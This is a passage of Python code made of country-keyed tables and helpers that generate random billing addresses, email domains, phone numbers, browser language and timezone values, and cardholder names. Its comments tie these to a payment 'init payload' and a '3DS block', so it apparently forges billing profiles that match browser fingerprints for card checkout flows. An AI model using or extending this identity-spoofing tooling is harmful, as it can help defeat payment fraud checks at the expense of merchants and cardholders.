    "FI": [("Helsinki", "18", "00100"), ("Tampere", "11", "33100")],
    "IS": [("Reykjavik", "1", "101"), ("Akureyri", "6", "600")],
    "MT": [("Valletta", "VLT", "VLT 1117"), ("Sliema", "SLM", "SLM 1540")],
    "CY": [("Nicosia", "01", "1010"), ("Limassol", "02", "3010")],
    "MC": [("Monaco", "MC", "98000"), ("Monte Carlo", "MC", "98030")],
    "BO": [("La Paz", "LP", "0000"), ("Santa Cruz de la Sierra", "SZ", "0000")],
    "VE": [("Caracas", "A", "1010"), ("Maracaibo", "V", "4001")],
    "HN": [("Tegucigalpa", "FM", "11101"), ("San Pedro Sula", "CR", "21101")],
    "SV": [("San Salvador", "SS", "1101"), ("Santa Ana", "SA", "2201")],
    "NI": [("Managua", "MN", "11001"), ("Leon", "LE", "21000")],
    "PR": [("San Juan", "SJ", "00901"), ("Ponce", "PO", "00730")],
    "JM": [("Kingston", "KN", "00000"), ("Montego Bay", "SJ", "00000")],
    "TT": [("Port of Spain", "POS", "100000"), ("San Fernando", "SFO", "000000")],
    "BB": [("Bridgetown", "BB", "BB11000"), ("Speightstown", "SP", "BB26000")],
    "BS": [("Nassau", "NP", "00000"), ("Freeport", "FP", "00000")],
    "BM": [("Hamilton", "HM", "HM 11"), ("St George", "GE", "GE 05")],
    "KY": [("George Town", "GT", "KY1-1000"), ("West Bay", "WB", "KY1-2000")],
    "GG": [("St Peter Port", "SPP", "GY1 1AA"), ("St Sampson", "SS", "GY2 4AA")],
    "JE": [("St Helier", "SH", "JE2 3AA"), ("St Brelade", "SB", "JE3 4AA")],
    "IM": [("Douglas", "DO", "IM1 1AA"), ("Ramsey", "RA", "IM8 1AA")],
    "AD": [("Andorra la Vella", "07", "AD500"), ("Escaldes-Engordany", "08", "AD700")],
    "SM": [("San Marino", "SM", "47890"), ("Serravalle", "SV", "47899")],
    "LI": [("Vaduz", "11", "9490"), ("Schaan", "07", "9494")],
    "FO": [("Torshavn", "ST", "100"), ("Klaksvik", "KL", "700")],
    "GL": [("Nuuk", "SM", "3900"), ("Sisimiut", "QE", "3911")],
    "GI": [("Gibraltar", "GIB", "GX11 1AA"), ("Gibraltar", "GIB", "GX11 1AA")],
    "MO": [("Macau", "MO", "999078"), ("Taipa", "MO", "999078")],
    "BN": [("Bandar Seri Begawan", "BM", "BE1110"), ("Kuala Belait", "KB", "KA1131")],
    "KH": [("Phnom Penh", "PN", "12000"), ("Siem Reap", "SR", "17000")],
    "LA": [("Vientiane", "VT", "01000"), ("Luang Prabang", "LP", "06000")],
    "MM": [("Yangon", "YN", "11181"), ("Mandalay", "MD", "05011")],
    "MV": [("Male", "MLE", "20026"), ("Hulhumale", "HUL", "23000")],
    "BT": [("Thimphu", "TH", "11001"), ("Paro", "PR", "12001")],
    "MN": [("Ulaanbaatar", "UB", "15160"), ("Erdenet", "ER", "41000")],
    "UZ": [("Tashkent", "TK", "100000"), ("Samarkand", "SM", "140100")],
    "KG": [("Bishkek", "GB", "720001"), ("Osh", "O", "723500")],
    "TJ": [("Dushanbe", "DU", "734000"), ("Khujand", "KH", "735700")],
    "TM": [("Ashgabat", "A", "744000"), ("Turkmenabat", "L", "746100")],
    "BY": [("Minsk", "MI", "220001"), ("Gomel", "HO", "246001")],
    "XK": [("Pristina", "PR", "10000"), ("Prizren", "PZ", "20000")],
    "US": [], "GB": [], "CA": [], "DE": [], "FR": [], "AU": [],
    "JP": [], "IT": [], "ES": [], "NL": [], "IE": [], "IN": [],
    "PL": [], "BE": [],
}

# Street names by address style. {n} is the house number.
_STREET_POOLS = {
    "anglo": ["High Street", "Station Road", "Church Lane", "Park Avenue", "Victoria Road", "Mill Lane"],
    "latin": ["Rue Victor Hugo", "Avenue de la Republique", "Via Garibaldi", "Calle Mayor", "Rua da Liberdade"],
    "germanic": ["Hauptstrasse", "Bahnhofstrasse", "Gartenweg", "Lindenallee", "Schillerstrasse"],
    "slavic": ["ul. Kvetna", "ul. Slnecnica", "ul. Mierova", "ul. Zahradna", "ul. Hlavna"],
    "nordic": ["Storgatan", "Keskuskatu", "Vestergade", "Kirkegata", "Hauptstrasse"],
    "turkic": ["Ataturk Caddesi", "Cumhuriyet Caddesi", "Istiklal Caddesi", "Bagdat Caddesi"],
    "arabic": ["King Fahd Road", "Al Olaya Street", "Corniche Road", "Sheikh Zayed Road"],
    "asian": ["Jalan Merdeka", "Sukhumvit Road", "Nguyen Hue", "Orchard Road"],
    "iberian": ["Avenida Paulista", "Calle Florida", "Avenida Libertador", "Carrera 7"],
}

_STYLE_BY_COUNTRY = {
    "US": "anglo", "GB": "anglo", "CA": "anglo", "IE": "anglo", "AU": "anglo",
    "NZ": "anglo", "ZA": "anglo", "NG": "anglo", "KE": "anglo", "GH": "anglo",
    "UG": "anglo", "SG": "anglo", "PH": "anglo", "IN": "anglo", "PK": "anglo",
    "LK": "anglo", "MT": "anglo", "CY": "anglo",
    "FR": "latin", "IT": "latin", "ES": "latin", "PT": "latin", "BE": "latin",
    "LU": "latin", "RO": "latin", "MD": "latin", "MC": "latin",
    "DE": "germanic", "AT": "germanic", "CH": "germanic",
    "PL": "slavic", "CZ": "slavic", "SK": "slavic", "HU": "slavic",
    "HR": "slavic", "SI": "slavic", "RS": "slavic", "BA": "slavic",
    "ME": "slavic", "MK": "slavic", "BG": "slavic", "UA": "slavic",
    "RU": "slavic", "LT": "slavic", "LV": "slavic", "EE": "slavic", "AL": "slavic",
    "SE": "nordic", "NO": "nordic", "DK": "nordic", "FI": "nordic", "IS": "nordic",
    "JM": "anglo", "TT": "anglo", "BB": "anglo", "BS": "anglo", "BM": "anglo",
    "KY": "anglo", "GG": "anglo", "JE": "anglo", "IM": "anglo", "GI": "anglo",
    "BO": "latin", "VE": "latin", "HN": "latin", "SV": "latin", "NI": "latin",
    "PR": "latin", "AD": "latin", "SM": "latin", "MO": "asian", "LI": "germanic",
    "FO": "nordic", "GL": "nordic", "BN": "asian", "KH": "asian", "LA": "asian",
    "MM": "asian", "MV": "asian", "BT": "asian", "MN": "asian", "UZ": "slavic",
    "KG": "slavic", "TJ": "slavic", "TM": "slavic", "BY": "slavic", "XK": "slavic",
    "TR": "turkic", "AZ": "turkic", "KZ": "turkic", "GE": "turkic", "AM": "turkic",
    "AE": "arabic", "SA": "arabic", "QA": "arabic", "KW": "arabic",
    "BH": "arabic", "OM": "arabic", "JO": "arabic", "LB": "arabic",
    "EG": "arabic", "MA": "arabic", "TN": "arabic", "DZ": "arabic", "IL": "arabic",
    "BR": "iberian", "MX": "iberian", "AR": "iberian", "CL": "iberian",
    "CO": "iberian", "PE": "iberian", "UY": "iberian", "PY": "iberian",
    "EC": "iberian", "CR": "iberian", "PA": "iberian", "DO": "iberian", "GT": "iberian",
    "MY": "asian", "TH": "asian", "VN": "asian", "ID": "asian",
    "HK": "asian", "TW": "asian", "KR": "asian", "CN": "asian",
    "JP": "asian", "BD": "asian", "NP": "asian",
}

# Countries whose postal code precedes the city in the written address.
_POSTAL_FIRST = {"GB", "DE", "AT", "CH", "NL", "BE", "LU", "FR", "IT", "ES", "PT",
                 "PL", "CZ", "SK", "HU", "RO", "BG", "HR", "SI", "RS", "BA", "ME",
                 "MK", "AL", "EE", "LV", "LT", "UA", "MD", "RU", "TR", "IL", "SE",
                 "NO", "DK", "FI", "IS", "JP", "KR", "CN", "TW", "HK"}

_EMAIL_DOMAINS = {
    "US": ["gmail.com", "yahoo.com", "outlook.com", "icloud.com"],
    "CA": ["gmail.com", "yahoo.ca", "outlook.com", "hotmail.com"],
    "GB": ["outlook.com", "yahoo.co.uk", "hotmail.co.uk", "icloud.com"],
    "DE": ["gmx.de", "web.de", "t-online.de", "outlook.com"],
    "FR": ["laposte.net", "orange.fr", "free.fr", "outlook.com"],
    "AU": ["gmail.com", "outlook.com", "yahoo.com.au", "icloud.com"],
    "JP": ["gmail.com", "yahoo.co.jp", "outlook.com", "icloud.com"],
    "IT": ["libero.it", "virgilio.it", "outlook.com", "gmail.com"],
    "ES": ["gmail.com", "yahoo.es", "outlook.com", "hotmail.com"],
    "NL": ["gmail.com", "outlook.com", "ziggo.nl", "hotmail.com"],
    "IE": ["gmail.com", "outlook.com", "yahoo.com", "icloud.com"],
    "IN": ["gmail.com", "yahoo.co.in", "outlook.com", "rediffmail.com"],
    "PL": ["gmail.com", "wp.pl", "o2.pl", "outlook.com"],
    "BE": ["gmail.com", "hotmail.com", "outlook.com", "skynet.be"],
    "AT": ["gmail.com", "gmx.at", "outlook.com", "aon.at"],
    "CH": ["gmail.com", "bluewin.ch", "outlook.com", "gmx.ch"],
    "PT": ["gmail.com", "sapo.pt", "outlook.com", "hotmail.com"],
    "GR": ["gmail.com", "otenet.gr", "outlook.com", "yahoo.gr"],
    "CZ": ["gmail.com", "seznam.cz", "outlook.com", "centrum.cz"],
    "SK": ["gmail.com", "zoznam.sk", "outlook.com", "centrum.sk"],
    "HU": ["gmail.com", "freemail.hu", "outlook.com", "citromail.hu"],
    "RO": ["gmail.com", "yahoo.ro", "outlook.com", "mail.ro"],
    "BG": ["gmail.com", "abv.bg", "outlook.com", "mail.bg"],
    "HR": ["gmail.com", "net.hr", "outlook.com", "yahoo.com"],
    "SI": ["gmail.com", "siol.net", "outlook.com", "yahoo.com"],
    "RS": ["gmail.com", "yahoo.com", "outlook.com", "hotmail.com"],
    "UA": ["gmail.com", "ukr.net", "outlook.com", "i.ua"],
    "RU": ["gmail.com", "yandex.ru", "mail.ru", "list.ru"],
    "TR": ["gmail.com", "hotmail.com.tr", "yandex.com.tr", "outlook.com"],
    "IL": ["gmail.com", "walla.co.il", "outlook.com", "yahoo.com"],
    "AE": ["gmail.com", "outlook.com", "yahoo.com", "emirates.net.ae"],
    "SA": ["gmail.com", "outlook.com", "yahoo.com", "hotmail.com"],
    "EG": ["gmail.com", "yahoo.com", "outlook.com", "hotmail.com"],
    "MA": ["gmail.com", "menara.ma", "outlook.com", "yahoo.fr"],
    "ZA": ["gmail.com", "webmail.co.za", "outlook.com", "yahoo.com"],
    "NG": ["gmail.com", "yahoo.com", "outlook.com", "hotmail.com"],
    "KE": ["gmail.com", "yahoo.com", "outlook.com", "hotmail.com"],
    "BR": ["gmail.com", "uol.com.br", "outlook.com", "bol.com.br"],
    "MX": ["gmail.com", "hotmail.com", "outlook.com", "yahoo.com.mx"],
    "AR": ["gmail.com", "hotmail.com", "outlook.com", "yahoo.com.ar"],
    "CL": ["gmail.com", "hotmail.com", "outlook.com", "yahoo.com"],
    "CO": ["gmail.com", "hotmail.com", "outlook.com", "yahoo.com"],
    "PE": ["gmail.com", "hotmail.com", "outlook.com", "yahoo.com"],
    "SG": ["gmail.com", "outlook.com", "yahoo.com.sg", "hotmail.com"],
    "MY": ["gmail.com", "yahoo.com.my", "outlook.com", "hotmail.com"],
    "TH": ["gmail.com", "hotmail.com", "outlook.com", "yahoo.com"],
    "VN": ["gmail.com", "yahoo.com.vn", "outlook.com", "hotmail.com"],
    "ID": ["gmail.com", "yahoo.co.id", "outlook.com", "hotmail.com"],
    "PH": ["gmail.com", "yahoo.com.ph", "outlook.com", "hotmail.com"],
    "HK": ["gmail.com", "yahoo.com.hk", "outlook.com", "hotmail.com"],
    "TW": ["gmail.com", "yahoo.com.tw", "outlook.com", "hotmail.com"],
    "KR": ["gmail.com", "naver.com", "daum.net", "outlook.com"],
    "CN": ["gmail.com", "qq.com", "163.com", "outlook.com"],
    "PK": ["gmail.com", "yahoo.com", "outlook.com", "hotmail.com"],
    "BD": ["gmail.com", "yahoo.com", "outlook.com", "hotmail.com"],
    "NZ": ["gmail.com", "outlook.com", "yahoo.co.nz", "icloud.com"],
    "SE": ["gmail.com", "hotmail.se", "outlook.com", "telia.com"],
    "NO": ["gmail.com", "hotmail.no", "outlook.com", "online.no"],
    "DK": ["gmail.com", "hotmail.dk", "outlook.com", "mail.dk"],
    "FI": ["gmail.com", "hotmail.fi", "outlook.com", "luukku.com"],
    "IS": ["gmail.com", "simnet.is", "outlook.com", "hotmail.com"],
}

_BROWSER_LANGS = {
    "US": "en-US", "CA": "en-CA", "GB": "en-GB", "IE": "en-IE", "AU": "en-AU",
    "NZ": "en-NZ", "ZA": "en-ZA", "NG": "en-NG", "KE": "en-KE", "GH": "en-GH",
    "UG": "en-UG", "SG": "en-SG", "PH": "en-PH", "IN": "en-IN", "PK": "en-PK",
    "LK": "en-LK", "DE": "de-DE", "AT": "de-AT", "CH": "de-CH", "FR": "fr-FR",
    "BE": "nl-BE", "NL": "nl-NL", "LU": "fr-LU", "IT": "it-IT", "ES": "es-ES",
    "PT": "pt-PT", "GR": "el-GR", "PL": "pl-PL", "CZ": "cs-CZ", "SK": "sk-SK",
    "HU": "hu-HU", "RO": "ro-RO", "BG": "bg-BG", "HR": "hr-HR", "SI": "sl-SI",
    "RS": "sr-RS", "BA": "bs-BA", "ME": "sr-ME", "MK": "mk-MK", "AL": "sq-AL",
    "EE": "et-EE", "LV": "lv-LV", "LT": "lt-LT", "UA": "uk-UA", "MD": "ro-MD",
    "GE": "ka-GE", "AM": "hy-AM", "AZ": "az-AZ", "KZ": "ru-KZ", "RU": "ru-RU",
    "TR": "tr-TR", "IL": "he-IL", "AE": "en-AE", "SA": "ar-SA", "QA": "ar-QA",
    "KW": "ar-KW", "BH": "ar-BH", "OM": "ar-OM", "JO": "ar-JO", "LB": "ar-LB",
    "EG": "ar-EG", "MA": "fr-MA", "TN": "ar-TN", "DZ": "ar-DZ", "BR": "pt-BR",
    "MX": "es-MX", "AR": "es-AR", "CL": "es-CL", "CO": "es-CO", "PE": "es-PE",
    "UY": "es-UY", "PY": "es-PY", "EC": "es-EC", "CR": "es-CR", "PA": "es-PA",
    "DO": "es-DO", "GT": "es-GT", "MY": "ms-MY", "TH": "th-TH", "VN": "vi-VN",
    "ID": "id-ID", "HK": "zh-HK", "TW": "zh-TW", "KR": "ko-KR", "JP": "ja-JP",
    "CN": "zh-CN", "BD": "bn-BD", "NP": "ne-NP", "TZ": "sw-TZ",
    "SE": "sv-SE", "NO": "nb-NO", "DK": "da-DK", "FI": "fi-FI", "IS": "is-IS",
    "MT": "en-MT", "CY": "el-CY", "MC": "fr-MC",
    "JM": "en-JM", "TT": "en-TT", "BB": "en-BB", "BS": "en-BS", "BM": "en-BM",
    "KY": "en-KY", "GG": "en-GG", "JE": "en-JE", "IM": "en-IM", "GI": "en-GI",
    "BO": "es-BO", "VE": "es-VE", "HN": "es-HN", "SV": "es-SV", "NI": "es-NI",
    "PR": "es-PR", "AD": "ca-AD", "SM": "it-SM", "LI": "de-LI", "FO": "fo-FO",
    "GL": "kl-GL", "MO": "zh-MO", "BN": "ms-BN", "KH": "km-KH", "LA": "lo-LA",
    "MM": "my-MM", "MV": "dv-MV", "BT": "dz-BT", "MN": "mn-MN", "UZ": "uz-UZ",
    "KG": "ky-KG", "TJ": "tg-TJ", "TM": "tk-TM", "BY": "be-BY", "XK": "sq-XK",
}

# Date.getTimezoneOffset() sign convention: minutes, positive west of UTC.
_BROWSER_TZ = {
    "US": "300", "CA": "300", "GB": "0", "IE": "0", "PT": "0", "GH": "0",
    "AU": "600", "NZ": "720", "DE": "60", "AT": "60", "CH": "60", "FR": "60",
    "BE": "60", "NL": "60", "LU": "60", "IT": "60", "ES": "60", "GR": "120",
    "PL": "60", "CZ": "60", "SK": "60", "HU": "60", "RO": "120", "BG": "120",
    "HR": "60", "SI": "60", "RS": "60", "BA": "60", "ME": "60", "MK": "60",
    "AL": "60", "EE": "120", "LV": "120", "LT": "120", "UA": "120", "MD": "120",
    "GE": "240", "AM": "240", "AZ": "240", "KZ": "300", "RU": "180", "TR": "180",
    "IL": "120", "AE": "240", "SA": "180", "QA": "180", "KW": "180", "BH": "180",
    "OM": "240", "JO": "180", "LB": "120", "EG": "120", "MA": "60", "TN": "60",
    "DZ": "60", "ZA": "120", "NG": "60", "KE": "180", "TZ": "180", "UG": "180",
    "BR": "180", "MX": "360", "AR": "180", "CL": "240", "CO": "300", "PE": "300",
    "UY": "180", "PY": "240", "EC": "300", "CR": "360", "PA": "300", "DO": "240",
    "GT": "360", "SG": "480", "MY": "480", "TH": "420", "VN": "420", "ID": "420",
    "PH": "480", "HK": "480", "TW": "480", "KR": "540", "JP": "540", "CN": "480",
    "IN": "330", "PK": "300", "BD": "360", "LK": "330", "NP": "345",
    "SE": "60", "NO": "60", "DK": "60", "FI": "120", "IS": "0",
    "MT": "60", "CY": "120", "MC": "60",
    "JM": "300", "TT": "240", "BB": "240", "BS": "300", "BM": "240", "KY": "300",
    "GG": "0", "JE": "0", "IM": "0", "GI": "60", "BO": "240", "VE": "240",
    "HN": "360", "SV": "360", "NI": "360", "PR": "240", "AD": "60", "SM": "60",
    "LI": "60", "FO": "0", "GL": "180", "MO": "480", "BN": "480", "KH": "420",
    "LA": "420", "MM": "390", "MV": "300", "BT": "360", "MN": "480", "UZ": "300",
    "KG": "360", "TJ": "300", "TM": "300", "BY": "180", "XK": "60",
}

# IANA zone per country (browser_timezone / init payload, and the 3DS block).
_BROWSER_ZONE = {
    "US": "America/New_York", "CA": "America/Toronto", "GB": "Europe/London",
    "IE": "Europe/Dublin", "AU": "Australia/Sydney", "NZ": "Pacific/Auckland",
    "DE": "Europe/Berlin", "AT": "Europe/Vienna", "CH": "Europe/Zurich",
    "FR": "Europe/Paris", "BE": "Europe/Brussels", "NL": "Europe/Amsterdam",
    "LU": "Europe/Luxembourg", "IT": "Europe/Rome", "ES": "Europe/Madrid",
    "PT": "Europe/Lisbon", "GR": "Europe/Athens", "PL": "Europe/Warsaw",
    "CZ": "Europe/Prague", "SK": "Europe/Bratislava", "HU": "Europe/Budapest",
    "RO": "Europe/Bucharest", "BG": "Europe/Sofia", "HR": "Europe/Zagreb",
    "SI": "Europe/Ljubljana", "RS": "Europe/Belgrade", "BA": "Europe/Sarajevo",
    "ME": "Europe/Podgorica", "MK": "Europe/Skopje", "AL": "Europe/Tirane",
    "EE": "Europe/Tallinn", "LV": "Europe/Riga", "LT": "Europe/Vilnius",
    "UA": "Europe/Kyiv", "MD": "Europe/Chisinau", "GE": "Asia/Tbilisi",
    "AM": "Asia/Yerevan", "AZ": "Asia/Baku", "KZ": "Asia/Almaty",
    "RU": "Europe/Moscow", "TR": "Europe/Istanbul", "IL": "Asia/Jerusalem",
    "AE": "Asia/Dubai", "SA": "Asia/Riyadh", "QA": "Asia/Qatar",
    "KW": "Asia/Kuwait", "BH": "Asia/Bahrain", "OM": "Asia/Muscat",
    "JO": "Asia/Amman", "LB": "Asia/Beirut", "EG": "Africa/Cairo",
    "MA": "Africa/Casablanca", "TN": "Africa/Tunis", "DZ": "Africa/Algiers",
    "ZA": "Africa/Johannesburg", "NG": "Africa/Lagos", "KE": "Africa/Nairobi",
    "TZ": "Africa/Dar_es_Salaam", "UG": "Africa/Kampala", "BR": "America/Sao_Paulo",
    "MX": "America/Mexico_City", "AR": "America/Argentina/Buenos_Aires",
    "CL": "America/Santiago", "CO": "America/Bogota", "PE": "America/Lima",
    "UY": "America/Montevideo", "PY": "America/Asuncion", "EC": "America/Guayaquil",
    "CR": "America/Costa_Rica", "PA": "America/Panama", "DO": "America/Santo_Domingo",
    "GT": "America/Guatemala", "SG": "Asia/Singapore", "MY": "Asia/Kuala_Lumpur",
    "TH": "Asia/Bangkok", "VN": "Asia/Ho_Chi_Minh", "ID": "Asia/Jakarta",
    "PH": "Asia/Manila", "HK": "Asia/Hong_Kong", "TW": "Asia/Taipei",
    "KR": "Asia/Seoul", "JP": "Asia/Tokyo", "CN": "Asia/Shanghai",
    "IN": "Asia/Kolkata", "PK": "Asia/Karachi", "BD": "Asia/Dhaka",
    "LK": "Asia/Colombo", "NP": "Asia/Kathmandu",
    "SE": "Europe/Stockholm", "NO": "Europe/Oslo", "DK": "Europe/Copenhagen",
    "FI": "Europe/Helsinki", "IS": "Atlantic/Reykjavik", "MT": "Europe/Malta",
    "CY": "Asia/Nicosia", "MC": "Europe/Monaco",
    "JM": "America/Jamaica", "TT": "America/Port_of_Spain", "BB": "America/Barbados",
    "BS": "America/Nassau", "BM": "Atlantic/Bermuda", "KY": "America/Cayman",
    "GG": "Europe/Guernsey", "JE": "Europe/Jersey", "IM": "Europe/Isle_of_Man",
    "GI": "Europe/Gibraltar", "BO": "America/La_Paz", "VE": "America/Caracas",
    "HN": "America/Tegucigalpa", "SV": "America/El_Salvador", "NI": "America/Managua",
    "PR": "America/Puerto_Rico", "AD": "Europe/Andorra", "SM": "Europe/San_Marino",
    "LI": "Europe/Vaduz", "FO": "Atlantic/Faroe", "GL": "America/Nuuk",
    "MO": "Asia/Macau", "BN": "Asia/Brunei", "KH": "Asia/Phnom_Penh",
    "LA": "Asia/Vientiane", "MM": "Asia/Yangon", "MV": "Indian/Maldives",
    "BT": "Asia/Thimphu", "MN": "Asia/Ulaanbaatar", "UZ": "Asia/Tashkent",
    "KG": "Asia/Bishkek", "TJ": "Asia/Dushanbe", "TM": "Asia/Ashgabat",
    "BY": "Europe/Minsk", "XK": "Europe/Belgrade", "GH": "Africa/Accra",
}

# dial code, mobile prefix (without trunk zero), remaining national digits
_PHONE_RULES = {
    "US": ("1", "", 10), "CA": ("1", "", 10), "GB": ("44", "7", 10),
    "IE": ("353", "8", 9), "AU": ("61", "4", 9), "NZ": ("64", "2", 9),
    "DE": ("49", "15", 10), "AT": ("43", "6", 10), "CH": ("41", "7", 9),
    "FR": ("33", "6", 9), "BE": ("32", "4", 9), "NL": ("31", "6", 9),
    "LU": ("352", "6", 9), "IT": ("39", "3", 10), "ES": ("34", "6", 9),
    "PT": ("351", "9", 9), "GR": ("30", "69", 10), "PL": ("48", "5", 9),
    "CZ": ("420", "7", 9), "SK": ("421", "9", 9), "HU": ("36", "2", 9),
    "RO": ("40", "7", 9), "BG": ("359", "8", 9), "HR": ("385", "9", 9),
    "SI": ("386", "3", 8), "RS": ("381", "6", 9), "BA": ("387", "6", 8),
    "ME": ("382", "6", 8), "MK": ("389", "7", 8), "AL": ("355", "6", 9),
    "EE": ("372", "5", 8), "LV": ("371", "2", 8), "LT": ("370", "6", 8),
    "UA": ("380", "9", 9), "MD": ("373", "6", 8), "GE": ("995", "5", 9),
    "AM": ("374", "9", 8), "AZ": ("994", "5", 9), "KZ": ("7", "7", 10),
    "RU": ("7", "9", 10), "TR": ("90", "5", 10), "IL": ("972", "5", 9),
    "AE": ("971", "5", 9), "SA": ("966", "5", 9), "QA": ("974", "3", 8),
    "KW": ("965", "5", 8), "BH": ("973", "3", 8), "OM": ("968", "9", 8),
    "JO": ("962", "7", 9), "LB": ("961", "3", 8), "EG": ("20", "1", 10),
    "MA": ("212", "6", 9), "TN": ("216", "2", 8), "DZ": ("213", "5", 9),
    "ZA": ("27", "8", 9), "NG": ("234", "8", 10), "KE": ("254", "7", 9),
    "GH": ("233", "2", 9), "TZ": ("255", "7", 9), "UG": ("256", "7", 9),
    "BR": ("55", "9", 11), "MX": ("52", "1", 10), "AR": ("54", "9", 10),
    "CL": ("56", "9", 9), "CO": ("57", "3", 10), "PE": ("51", "9", 9),
    "UY": ("598", "9", 8), "PY": ("595", "9", 9), "EC": ("593", "9", 9),
    "CR": ("506", "8", 8), "PA": ("507", "6", 8), "DO": ("1", "", 10),
    "GT": ("502", "5", 8), "SG": ("65", "8", 8), "MY": ("60", "1", 9),
    "TH": ("66", "8", 9), "VN": ("84", "9", 9), "ID": ("62", "8", 10),
    "PH": ("63", "9", 10), "HK": ("852", "5", 8), "TW": ("886", "9", 9),
    "KR": ("82", "1", 10), "JP": ("81", "9", 10), "CN": ("86", "1", 11),
    "IN": ("91", "9", 10), "PK": ("92", "3", 10), "BD": ("880", "1", 10),
    "LK": ("94", "7", 9), "NP": ("977", "9", 10),
    "SE": ("46", "7", 9), "NO": ("47", "4", 8), "DK": ("45", "2", 8),
    "FI": ("358", "4", 9), "IS": ("354", "6", 7), "MT": ("356", "7", 8),
    "CY": ("357", "9", 8), "MC": ("377", "6", 8),
    "JM": ("1", "", 10), "TT": ("1", "", 10), "BB": ("1", "", 10), "BS": ("1", "", 10),
    "BM": ("1", "", 10), "KY": ("1", "", 10), "GG": ("44", "7", 10), "JE": ("44", "7", 10),
    "IM": ("44", "7", 10), "GI": ("350", "5", 8), "BO": ("591", "7", 8),
    "VE": ("58", "4", 10), "HN": ("504", "9", 8), "SV": ("503", "7", 8),
    "NI": ("505", "8", 8), "PR": ("1", "", 10), "AD": ("376", "6", 8),
    "SM": ("378", "6", 9), "LI": ("423", "7", 8), "FO": ("298", "2", 6),
    "GL": ("299", "4", 6), "MO": ("853", "6", 8), "BN": ("673", "8", 7),
    "KH": ("855", "1", 9), "LA": ("856", "2", 9), "MM": ("95", "9", 9),
    "MV": ("960", "7", 7), "BT": ("975", "1", 8), "MN": ("976", "8", 8),
    "UZ": ("998", "9", 9), "KG": ("996", "5", 9), "TJ": ("992", "9", 9),
    "TM": ("993", "6", 8), "BY": ("375", "2", 9), "XK": ("383", "4", 8),
}


def _pick_billing(iso2):
    iso2 = re.sub(r"[^A-Z]", "", (iso2 or "US").upper())
    if len(iso2) != 2:
        iso2 = "US"

    if iso2 in _BILLING_ADDRESSES and _BILLING_ADDRESSES[iso2]:
        return random.choice(_BILLING_ADDRESSES[iso2]), iso2

    cities = _BILLING_CITIES.get(iso2) or _BILLING_CITIES["US"] or [("New York", "NY", "10001")]
    if not _BILLING_CITIES.get(iso2):
        iso2 = "US"
    city, region, postal = random.choice(cities)
    street = random.choice(_STREET_POOLS.get(_STYLE_BY_COUNTRY.get(iso2, "anglo"), _STREET_POOLS["anglo"]))
    number = random.randint(1, 240)
    line1 = f"{number} {street}"
    if iso2 in _POSTAL_FIRST:
        line1 = f"{street} {number}"
    return (line1, city, region, postal), iso2


def _email_domain(iso2):
    domains = _EMAIL_DOMAINS.get(iso2, ["gmail.com", "outlook.com", "yahoo.com", "icloud.com"])
    return random.choice(domains)


def _phone_e164(iso2):
    iso2 = re.sub(r"[^A-Z]", "", (iso2 or "US").upper())
    rule = _PHONE_RULES.get(iso2, _PHONE_RULES["US"])
    dial, prefix, digits = rule
    body = prefix + "".join(random.choice("0123456789") for _ in range(max(1, digits - len(prefix))))
    if dial == "1" and body[0] in "01":
        # NANP area codes never start with 0 or 1
        body = random.choice("23456789") + body[1:]
    return f"+{dial}{body}"


# Cardholder names per language so the name on the billing block matches the
# country the address and phone already point at.
_NAME_POOLS = {
    "en": (["John", "Jane", "Alex", "Chris", "Sam", "Taylor", "Jordan", "Logan", "Emily", "Daniel"],
           ["Smith", "Doe", "Brown", "Miller", "Wilson", "Davis", "Moore", "Taylor", "Clark", "Walker"]),
    "de": (["Lukas", "Anna", "Felix", "Julia", "Maximilian", "Lea", "Jonas", "Laura"],
           ["Mueller", "Schmidt", "Schneider", "Fischer", "Weber", "Wagner", "Becker", "Hoffmann"]),
    "fr": (["Lucas", "Camille", "Hugo", "Chloe", "Nathan", "Manon", "Louis", "Sarah"],
           ["Martin", "Bernard", "Dubois", "Thomas", "Robert", "Petit", "Durand", "Leroy"]),
    "it": (["Luca", "Giulia", "Marco", "Sofia", "Andrea", "Chiara", "Matteo", "Elena"],
           ["Rossi", "Russo", "Ferrari", "Esposito", "Bianchi", "Romano", "Colombo", "Ricci"]),
    "es": (["Alejandro", "Lucia", "Daniel", "Marta", "Pablo", "Elena", "Javier", "Carmen"],
           ["Garcia", "Rodriguez", "Gonzalez", "Fernandez", "Lopez", "Martinez", "Sanchez", "Perez"]),
    "pt": (["Joao", "Maria", "Pedro", "Ana", "Lucas", "Beatriz", "Rafael", "Julia"],
           ["Silva", "Santos", "Oliveira", "Souza", "Lima", "Pereira", "Costa", "Almeida"]),
    "nl": (["Daan", "Emma", "Sem", "Julia", "Lars", "Sophie", "Bram", "Anna"],
           ["De Jong", "Jansen", "De Vries", "Van Dijk", "Bakker", "Visser", "Smit", "Meijer"]),
    "pl": (["Jakub", "Zofia", "Kacper", "Julia", "Szymon", "Maja", "Antoni", "Hanna"],
           ["Nowak", "Kowalski", "Wisniewski", "Wojcik", "Kowalczyk", "Kaminski", "Lewandowski", "Zielinski"]),
    "cs": (["Jakub", "Tereza", "Jan", "Eliška", "Tomas", "Anna", "Petr", "Katerina"],
           ["Novak", "Svoboda", "Dvorak", "Cerny", "Prochazka", "Kucera", "Vesely", "Horak"]),
    "hu": (["Bence", "Anna", "Máté", "Zsófia", "Levente", "Boglárka", "Dávid", "Réka"],
           ["Nagy", "Kovacs", "Toth", "Szabo", "Horvath", "Varga", "Kiss", "Molnar"]),
    "ro": (["Andrei", "Maria", "Alexandru", "Elena", "Mihai", "Ioana", "Stefan", "Andreea"],
           ["Popescu", "Ionescu", "Popa", "Radu", "Dumitru", "Stoica", "Stan", "Gheorghe"]),
    "tr": (["Mehmet", "Zeynep", "Mustafa", "Elif", "Ahmet", "Defne", "Emre", "Selin"],
           ["Yilmaz", "Kaya", "Demir", "Sahin", "Celik", "Yildiz", "Yildirim", "Ozturk"]),
    "ru": (["Ivan", "Anna", "Dmitri", "Elena", "Sergei", "Olga", "Alexei", "Tatiana"],
           ["Ivanov", "Smirnov", "Kuznetsov", "Popov", "Sokolov", "Lebedev", "Kozlov", "Novikov"]),
    "ja": (["Haruto", "Yui", "Ren", "Aoi", "Sota", "Hina", "Riku", "Mei"],
           ["Sato", "Suzuki", "Takahashi", "Tanaka", "Watanabe", "Ito", "Yamamoto", "Nakamura"]),
    "ko": (["Minjun", "Seoyeon", "Jihoon", "Jiwoo", "Hyunwoo", "Somin", "Junseo", "Yerin"],
           ["Kim", "Lee", "Park", "Choi", "Jung", "Kang", "Cho", "Yoon"]),
    "zh": (["Wei", "Fang", "Jun", "Yan", "Hao", "Xin", "Lei", "Jing"],
